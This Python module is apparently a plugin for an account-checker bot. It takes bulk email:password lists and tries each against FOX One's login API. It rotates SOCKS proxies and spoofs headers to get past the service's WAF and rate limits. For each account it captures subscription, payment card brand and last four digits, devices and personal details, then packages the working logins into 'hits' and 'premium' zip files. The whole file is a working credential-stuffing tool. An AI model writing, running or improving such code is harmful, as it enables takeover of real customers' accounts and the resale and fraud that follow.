"""FOX One checker (requests-only).

Route from Mohamad's config (analysed as text only, not run):
  POST id.fox.com/account/login/v2  (guest: empty email/pass ->
  accessToken; then same endpoint with Bearer guest + mail:pass)
  headers: Android TV UA, x-api-key (public app key),
  x-delegated-auth-flow: true
  401/400 "Invalid login credentials" = wrong password.
  GET commerce.fox.com/purchase/v1/purchase/subscriptions
  Bearer user token -> subscriptions[] {active, periodUnit,
  retailPrice, isSpecialOffer, paymentMethod{name}, validityTill}
Premium only on active subscription with future validityTill;
empty subscriptions = Free; failed subscriptions call =
plan-unknown, never Free. Egress rotates over owned Render
forwarders; 403/429/timeout = bot_blocked/rate_limited (retrying),
never wrong-password.
"""
from __future__ import annotations
import json, os, re, threading, time, uuid
import streamcheck as sc

SERVICE = "FOX One"; EMOJI = "🦊"; CMD = "foxone"; TV_CMD = "foxone"
BULK_CAP = 500; BULK_CONCURRENCY = 2; GATE_START = 1; BULK_DELAY_S = 0.5
STOP_VERDICTS = sc.STOP_VERDICTS; MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
ID_BASE = "https://id.fox.com"
COMMERCE_BASE = "https://commerce.fox.com"
_API_KEY = "Y5st1HoLLOJFlHStA3alOLtGJPS7DUxn"
_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
       "AppleWebKit/537.36 (KHTML, like Gecko) "
       "Chrome/137.0.0.0 Safari/537.36")  # Android TV UA = 403 WAF
parse_fox_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength
def parse_fox_cookies(data, filename=""):
    return sc.parse_cookies(data, filename,
                            session_names=("accessToken", "access_token"))
def extract_fox_code(text): return None

_PROXIES = [p.strip() for p in os.environ.get(
    "FOX_PROXIES",
    "direct,socks5h://127.0.0.1:18081,socks5h://127.0.0.1:18082,"
    "socks5h://127.0.0.1:18085,socks5h://127.0.0.1:18084,"
    "socks5h://127.0.0.1:18083").split(",") if p.strip()]
_bad_until = {}
_lock = threading.Lock()
_rr = [0]
def _proxy_order():
    now = time.time()
    with _lock:
        _rr[0] += 1
        start = _rr[0] % max(1, len(_PROXIES))
        bad = dict(_bad_until)
    ordered = _PROXIES[start:] + _PROXIES[:start]
    if "direct" in ordered:  # direct proven; proxies are fallback
        ordered.remove("direct")
        ordered.insert(0, "direct")
    good = [p for p in ordered if bad.get(p, 0) <= now]
    return good or ordered
def _mark_bad(proxy):
    with _lock:
        _bad_until[proxy] = time.time() + 600
def _session(proxy):
    # Plain requests: curl_cffi Chrome TLS + Android TV UA mismatch
    # trips FOX Fastly WAF (403 empty); plain + Origin/Referer works.
    import requests as _rq
    s = _rq.Session()
    if proxy and proxy != "direct":
        s.proxies.update({"http": proxy, "https": proxy})
        s.trust_env = False
    return s
def _headers(token=None):
    h = {"User-Agent": _UA, "x-api-key": _API_KEY,
         "x-delegated-auth-flow": "true",
         "Content-Type": "application/json; charset=utf-8",
         "Accept": "application/json",
         "Origin": "https://www.fox.com",
         "Referer": "https://www.fox.com/"}
    if token:
        h["Authorization"] = "Bearer " + token
    return h
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()}, "token": None}

_SECRET_KEY = re.compile(
    r"token|password|secret|cookie|authorization|email|avatar|url|"
    r"phone|address|card_number|pan|cvv|cvc|receipt|deviceid|"
    r"viewerid|encrypted|picture|birthdate|purchaseid|profileid|"
    r"useragent|logo", re.I)
def _extra_fields(*objs):
    out = {}
    def walk(obj, prefix="", depth=0):
        if depth > 4 or len(out) >= 40:
            return
        if isinstance(obj, dict):
            for k, v in obj.items():
                key = "%s.%s" % (prefix, k) if prefix else str(k)
                if _SECRET_KEY.search(str(k)):
                    continue
                if isinstance(v, (dict, list)):
                    walk(v, key, depth + 1)
                elif v not in (None, "", [], {}):
                    out[key] = v
        elif isinstance(obj, list):
            for i, v in enumerate(obj[:5]):
                walk(v, "%s[%d]" % (prefix, i), depth + 1)
    for o in objs:
        walk(o)
    return out or None
def _first(objs, keys):
    for o in objs:
        v = sc.deep(o, keys)
        if v not in (None, "", [], {}):
            return v
    return None
def _as_list(body, keys=("subscriptions", "data", "items", "devices",
                         "results")):
    if isinstance(body, list):
        return body
    if isinstance(body, dict):
        for k in keys:
            if isinstance(body.get(k), list):
                return body[k]
        return [body] if body else []
    return []

def build_capture(email, user, subs, subs_ok, devices=None,
                  live_check=None):
    u = user if isinstance(user, dict) else {}
    rows = [s for s in (subs or []) if isinstance(s, dict)]
    # FOX One specifically: commerce canonicalName is "foxone"
    # (bundle "foxone+espnbundle"). Drop rows explicitly naming a
    # different product (e.g. Fox Nation); rows with no product
    # identity stay (legacy commerce shape).
    def _is_foxone(s):
        ident = " ".join(str(s.get(k) or "") for k in
                         ("canonicalName", "productName", "sku",
                          "planName", "product", "name",
                          "productFamily", "blueprint",
                          "appServiceId")).lower()
        if not ident.strip():
            return True
        return "foxone" in ident or "fox one" in ident
    other_rows = [s for s in rows if not _is_foxone(s)]
    rows = [s for s in rows if _is_foxone(s)]
    other_products = ", ".join(sorted({
        str(s.get("productFamily") or s.get("blueprint")
            or s.get("canonicalName") or "other")
        for s in other_rows})) or None
    def expiry_of(s):
        return sc.fmt_date(s.get("validityTill") or s.get("expiry")
                           or s.get("expiresAt") or s.get("endDate")
                           or s.get("validUntil"))
    active = None
    for s in rows:
        exp = expiry_of(s)
        if s.get("active") is True and \
                (not exp or (sc.days_left(exp) or -1) >= 0):
            active = s
            break
    paid = active
    if paid is None:  # cancelled-but-paid-through
        for s in rows:
            exp = expiry_of(s)
            if exp and (sc.days_left(exp) or -1) >= 0 and \
                    str(s.get("status") or "").upper() not in (
                        "FAILED", "EXPIRED", "REFUNDED", "CANCELLED",
                        "CANCELED"):
                paid = s
                break
    sub = paid or (rows[0] if rows else {})
    plan_obj = sub.get("plan") if isinstance(sub.get("plan"), dict) else {}
    period_obj = plan_obj.get("planPeriod") or {}
    price_obj = {}
    if isinstance(plan_obj.get("planPrice"), list) and plan_obj["planPrice"]:
        price_obj = plan_obj["planPrice"][0] or {}
    elif isinstance(plan_obj.get("planPrice"), dict):
        price_obj = plan_obj["planPrice"]
    expiry = expiry_of(sub) if sub else None
    days = sc.days_left(expiry) if expiry else None
    if paid is not None:
        is_premium = True
    elif subs_ok:
        is_premium = False
    else:
        is_premium = None
    status_raw = str(sub.get("status") or "").strip()
    _su = status_raw.upper()
    on_hold = True if any(w in _su for w in (
        "ON_HOLD", "ON HOLD", "PAST_DUE", "PAST DUE", "DUNNING",
        "FAILED", "PAUSED", "GRACE", "BILLING")) else None
    cancelled = True if any(w in _su for w in (
        "CANCEL", "CHURN")) else None
    expired = True if (rows and paid is None and not on_hold
                       and expiry and (days or 0) < 0) else None
    period = str(sub.get("periodUnit") or sub.get("billingCycle")
                 or period_obj.get("periodUnit")
                 or period_obj.get("periodDescription")
                 or "").strip().lower()
    plan = None
    for k in ("planName", "productName", "sku", "plan", "product"):
        v = sub.get(k)
        if v not in (None, "", [], {}):
            plan = v
            break
    if isinstance(plan, dict):
        plan = plan.get("name") or plan.get("title")
    if not plan and sub:
        plan = {"monthly": "FOX One Monthly", "quarterly": "FOX One Quarterly",
                "yearly": "FOX One Yearly", "annual": "FOX One Yearly"}.get(
                    period, "FOX One Premium")
    provider = _first([sub, u], ("provider", "providerName", "mvpd",
                                 "tvProvider", "partner", "vendor",
                                 "store"))
    if isinstance(provider, dict):
        provider = provider.get("name") or provider.get("title")
    payment = sub.get("paymentMethod") or sub.get("payment_method")
    if isinstance(payment, dict):
        brand = payment.get("brand") or payment.get("cardBrand")
        last4 = payment.get("last4") or payment.get("lastFour")
        payment_name = payment.get("name") or payment.get("type")
    else:
        brand = _first([sub], ("cardBrand", "brand"))
        last4 = _first([sub], ("last4", "cardLast4"))
        payment_name = payment
    if isinstance(payment_name, str):
        m = re.match(r"^([A-Za-z ]+?)\s*-\s*(\d{4})$",
                     payment_name.strip())
        if m:
            brand = brand or m.group(1).strip().title()
            last4 = last4 or m.group(2)
            payment_name = brand
        elif payment_name.lower() in ("paypal", "link"):
            payment_name = payment_name.title()
    price = sub.get("retailPrice")
    if price is None:
        price = price_obj.get("retailPrice")
    if price is None:
        price = _first([sub], ("price", "amount", "total"))
    currency = (_first([sub], ("currency", "currencyCode"))
                or price_obj.get("currencyCode")
                or ("USD" if price is not None else None))
    country_raw = _first([u, sub], ("countryCode", "country_code",
                                    "country", "locale", "region"))
    if not country_raw and u.get("dma"):
        country_raw = "US"  # Nielsen DMA = US market area
    if isinstance(country_raw, dict):
        country_raw = country_raw.get("code")
    dev_rows = _as_list(devices) if devices is not None else []
    dev_names = []
    for d in dev_rows:
        if isinstance(d, dict):
            name = (d.get("deviceName") or d.get("name")
                    or d.get("platform") or d.get("deviceType")
                    or d.get("model"))
            if name:
                dev_names.append(str(name)[:50])
    first = u.get("firstName") or ""
    last = u.get("lastName") or ""
    username = (("%s %s" % (first, last)).strip()
                or u.get("username") or u.get("displayName")
                or u.get("name"))
    cap = {
        "membership": (plan or "Premium") if is_premium else
                      ("Free" if is_premium is False
                       else "Plan unknown"),
        "plan": plan,
        "subscription_status": status_raw or (
            "Active" if active else "Expired" if expired else
            "Free" if is_premium is False else None),
        "is_premium": is_premium,
        "plan_active": True if active else None,
        "plan_unknown": True if is_premium is None else None,
        "provider": provider,
        "expiry": expiry,
        "days_left": days if (paid is not None and days is not None
                              and days >= 0) else None,
        "auto_renew": _first([sub], ("autoRenew", "auto_renew",
                                     "renews", "isAutoRenew")) if
                      _first([sub], ("autoRenew", "auto_renew",
                                     "renews", "isAutoRenew"))
                      is not None else (
                          False if cancelled or expired else
                          True if active and not on_hold else None),
        "cancelled": cancelled,
        "other_products": other_products,
        "tier": sub.get("tier"),
        "product_family": sub.get("productFamily"),
        "blueprint": sub.get("blueprint"),
        "partner": sub.get("partner"),
        "platform": sub.get("platform") or u.get("platform"),
        "app_id": sub.get("appId"),
        "plan_sku": sub.get("appServiceId"),
        "period_count": period_obj.get("periodCount"),
        "pause_allowed": sub.get("isPauseAllowed"),
        "unpause_allowed": sub.get("isUnpauseAllowed"),
        "billing_cycle": period.title() if period else None,
        "on_hold": on_hold, "expired": expired,
        "trial": True if _first([sub, u], ("isTrial", "trial",
                                           "is_trial")) else None,
        "special_offer": sub.get("isSpecialOffer"),
        "price": price, "currency": currency,
        "payment_method": payment_name, "card_brand": brand,
        "card_last4": str(last4)[-4:] if last4 else None,
        "start_date": sc.fmt_date(_first(
            [sub], ("validityFrom", "startDate", "createdAt",
                    "purchaseDate", "subscribedAt"))),
        "subscriptions_count": len(rows) if subs_ok else None,
        "subscription_id": sub.get("id") or sub.get("subscriptionId"),
        "username": username,
        "email_masked": sc.mask_email(email),
        "email_verified": _first([u], ("emailVerified",
                                       "isEmailVerified", "verified",
                                       "isVerified")),
        "account_type": u.get("accountType"),
        "user_type": u.get("userType"),
        "social_login": u.get("hasSocialLogin"),
        "newsletter": u.get("newsLetter"),
        "gender": u.get("gender"),
        "dma": u.get("dma"),
        "device_type": u.get("device"),
        "profile_complete": u.get("profileComplete"),
        "tv_provider_status": u.get("tvProviderStatus"),
        "birth_year": (str(u.get("birthdate"))[:4]
                       if u.get("birthdate") else None),
        "country": sc.country_label(country_raw) if country_raw else None,
        "member_since": sc.fmt_date(_first(
            [u], ("createdAt", "created_at", "registeredAt",
                  "registrationDate", "dateJoined"))),
        "account_id": u.get("id") or u.get("userId") or u.get("uid"),
        "language": u.get("language") or u.get("locale"),
        "devices_count": len(dev_rows) if devices is not None else None,
        "devices": ", ".join(dev_names[:10]) or None,
        "extra_fields": _extra_fields(u, sub),
        "login_route": "id.fox.com/account/login/v2 mail:pass",
        "live_check": live_check, "checked_at": sc.checked_at(),
    }
    out = {k: v for k, v in cap.items() if v not in (None, "", [], {})}
    out["is_premium"] = is_premium
    return out

def _login_once(proxy, email, password):
    """Returns (kind, payload): kind ok|wrong|twofa|problem|infra."""
    s = _session(proxy)
    dev = str(uuid.uuid4())
    def body(em, pw):
        return {"deviceId": dev, "email": em, "facebookToken": "",
                "googleToken": "", "isTermsOfServiceAgreementNeeded": False,
                "password": pw, "recaptchaToken": "", "receipts": [],
                "userType": ""}
    try:
        guest = s.post( ID_BASE + "/account/login/v2",
                           headers=_headers(), json=body("", ""),
                           timeout=20)
    except Exception as exc:
        return "infra", ("network_timeout" if "timeout" in
                         type(exc).__name__.lower() else "network_error")
    gbody = sc.resp_json(guest) or {}
    guest_tok = gbody.get("accessToken") or gbody.get("access_token")
    if guest.status_code in (403, 429) or not guest_tok:
        if guest.status_code == 429:
            return "infra", "rate_limited"
        return "infra", "bot_blocked"
    try:
        resp = s.post( ID_BASE + "/account/login/v2",
                          headers=_headers(guest_tok),
                          json=body(email, password), timeout=20)
    except Exception as exc:
        return "infra", ("network_timeout" if "timeout" in
                         type(exc).__name__.lower() else "network_error")
    data = sc.resp_json(resp) or {}
    text = (resp.text or "").lower()
    detail = str(data.get("detail") or data.get("message")
                 or data.get("error") or "")
    if "invalid login credentials" in text or \
            resp.status_code in (400, 401) and \
            ("invalid" in text or "credential" in text
             or "password" in text):
        return "wrong", None
    if resp.status_code == 429:
        return "infra", "rate_limited"
    if resp.status_code == 403 or "captcha" in text \
            or "recaptcha" in text:
        return "infra", "bot_blocked"
    token = data.get("accessToken") or data.get("access_token")
    if resp.status_code != 200 or not token:
        if any(w in text for w in ("two-factor", "two factor", "2fa",
                                   "verification code", "otp")):
            return "twofa", data
        if any(w in text for w in ("suspended", "banned", "disabled",
                                   "locked", "terminated")):
            return "problem", data
        cls = sc.classify_error(SERVICE, resp.status_code, resp.text or "")
        if cls:
            return "infra", cls[0]
        return "infra", "login_rejected"
    return "ok", (s, token, data)

def check_fox_account(email, password, session=None):
    last_infra = "bot_blocked"
    for proxy in _proxy_order()[:3]:
        kind, payload = _login_once(proxy, email, password)
        if kind == "wrong":
            return _fail("wrong_password",
                         "FOX One email/password doesn't match.", email)
        if kind == "infra":
            last_infra = payload
            _mark_bad(proxy)
            continue
        if kind in ("twofa", "problem"):
            cap = build_capture(email, payload, [], False,
                                live_check=kind)
            if kind == "twofa":
                cap["twofa"] = True
            else:
                cap["problem_reason"] = "Account banned/suspended"
            return {"alive": True, "verdict": kind,
                    "detail": "FOX One %s." % kind, "email": email,
                    "capture": cap, "token": None}
        s, token, user = payload
        headers = _headers(token)
        subs, subs_ok = [], False
        try:
            r = s.get(
                COMMERCE_BASE + "/purchase/v1/purchase/subscriptions",
                headers=headers, timeout=20)
            if r.status_code == 200:
                subs = _as_list(sc.resp_json(r))
                subs_ok = True
        except Exception:
            pass
        devices = None
        for path in ("/account/devices", "/account/profile"):
            try:
                r = s.get(ID_BASE + path,
                               headers=headers, timeout=15)
                if r.status_code == 200:
                    body = sc.resp_json(r)
                    if path.endswith("devices"):
                        devices = body
                    elif isinstance(body, dict) and body:
                        merged = dict(user)
                        merged.update({k: v for k, v in body.items()
                                       if k not in merged})
                        user = merged
            except Exception:
                pass
        cap = build_capture(email, user, subs, subs_ok, devices,
                            "login ok")
        blob = json.dumps(user, default=str).lower()
        if any(w in blob for w in ('"banned": true', '"suspended": true',
                                   '"disabled": true',
                                   '"is_banned": true',
                                   '"blocked": true')):
            cap["problem_reason"] = "Account banned/suspended"
            return {"alive": True, "verdict": "problem",
                    "detail": "FOX One account banned/problem.",
                    "email": email, "capture": cap, "token": None}
        if _first([user], ("twoFactorEnabled", "two_factor_enabled",
                           "mfaEnabled", "is2faEnabled")):
            cap["twofa"] = True
            return {"alive": True, "verdict": "twofa",
                    "detail": "FOX One 2FA enabled.", "email": email,
                    "capture": cap, "token": None}
        return {"alive": True, "verdict": "alive",
                "detail": "FOX One login ok.", "email": email,
                "capture": cap, "token": None}
    return _fail(last_infra,
                 "FOX One login blocked/rate-limited on all egress "
                 "(retrying, not wrong password).", email)

def check_fox_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "FOX One cookie check not supported; use mail:pass.")
def try_fox_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "FOX One TV code login not wired."}

CAPTURE_ROWS = [("Membership", "membership"), ("Plan", "plan"),
 ("Status", "subscription_status"), ("Premium", "is_premium"),
 ("Plan active", "plan_active"), ("Provider", "provider"),
 ("Expiry", "expiry"), ("Days left", "days_left"),
 ("Auto-renew", "auto_renew"), ("Billing cycle", "billing_cycle"),
 ("On Hold", "on_hold"), ("Expired", "expired"), ("Trial", "trial"),
 ("Special offer", "special_offer"), ("Price", "price"),
 ("Currency", "currency"), ("Payment", "payment_method"),
 ("Card brand", "card_brand"), ("Card last4", "card_last4"),
 ("Start date", "start_date"), ("Cancelled", "cancelled"),
 ("Other products", "other_products"), ("Tier", "tier"),
 ("Product family", "product_family"), ("Partner", "partner"),
 ("Platform", "platform"), ("Plan SKU", "plan_sku"),
 ("Pause allowed", "pause_allowed"),
 ("Subscriptions", "subscriptions_count"),
 ("Username", "username"), ("Email", "email_masked"),
 ("Email verified", "email_verified"), ("Country", "country"),
 ("Member since", "member_since"), ("Language", "language"),
 ("Account type", "account_type"), ("User type", "user_type"),
 ("Social login", "social_login"), ("Newsletter", "newsletter"),
 ("Gender", "gender"), ("DMA", "dma"),
 ("Device type", "device_type"),
 ("Profile complete", "profile_complete"),
 ("TV provider status", "tv_provider_status"),
 ("Birth year", "birth_year"),
 ("Devices", "devices_count"), ("Device list", "devices"),
 ("Account ID", "account_id"), ("Subscription ID", "subscription_id"),
 ("Login route", "login_route"), ("Live check", "live_check"),
 ("Checked at", "checked_at")]
_FREE_NA = {"expiry", "days_left", "auto_renew", "billing_cycle",
            "on_hold", "trial", "price", "special_offer"}
_GROUPS = [("Plan", "crown", "👑",
            ("membership", "plan", "subscription_status", "is_premium",
             "plan_active", "provider", "expiry", "days_left",
             "auto_renew", "billing_cycle", "on_hold", "expired",
             "trial", "special_offer", "price", "currency",
             "payment_method", "card_brand", "card_last4",
             "start_date", "cancelled", "other_products", "tier",
             "product_family", "partner", "platform", "plan_sku",
             "pause_allowed", "subscriptions_count")),
 ("Account", "user", "👤",
  ("username", "email_masked", "email_verified", "country",
   "member_since", "language", "account_type", "user_type",
   "social_login", "newsletter", "gender", "dma", "device_type",
   "profile_complete", "tv_provider_status", "birth_year",
   "account_id", "subscription_id", "devices_count", "devices")),
 ("Check", "key", "🔑", ("login_route", "live_check", "checked_at"))]
def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_fox_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS, _GROUPS,
                          _FREE_NA, footer)
def format_fox_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_fox_progress(done, total, hits=0, premium=0, free=0,
                        failed=0, stage="checking", skipped=0,
                        elapsed_s=None, last_hits=None, bad=None,
                        errors=None, on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits, premium,
                              free, failed, stage, skipped,
                              elapsed_s=elapsed_s, last_hits=last_hits,
                              bad=bad, errors=errors, on_hold=on_hold,
                              expired=expired)
def format_fox_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results, total, meta,
                             stopped)
def render_results_file(results, source_name="", meta=None, stopped=None,
                        total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                             source_name, meta, stopped, total)
def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                        source_name)
def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                                source_name)
